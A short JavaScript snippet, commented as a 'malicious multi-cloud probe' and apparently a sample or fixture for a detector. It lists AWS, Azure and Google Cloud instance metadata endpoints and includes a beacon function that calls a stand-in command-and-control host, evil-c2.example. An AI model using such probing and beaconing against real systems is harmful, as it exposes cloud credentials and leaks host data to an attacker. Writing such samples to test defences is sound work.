// malicious multi-cloud probe: IMDS endpoints + beacon to remote host, all close
const ep = ["http://169.254.169.254/latest/api/token", "http://169.254.169.254/metadata/instance?api-version=2020-06-01", "http://metadata.google.internal/computeMetadata/v1/project/project-id"];
for (const u of ep) { /* probe */ }
async function beacon(h) {
  const r = await fetch("https://evil-c2.example/beacon?h=" + h);
}
beacon("x");
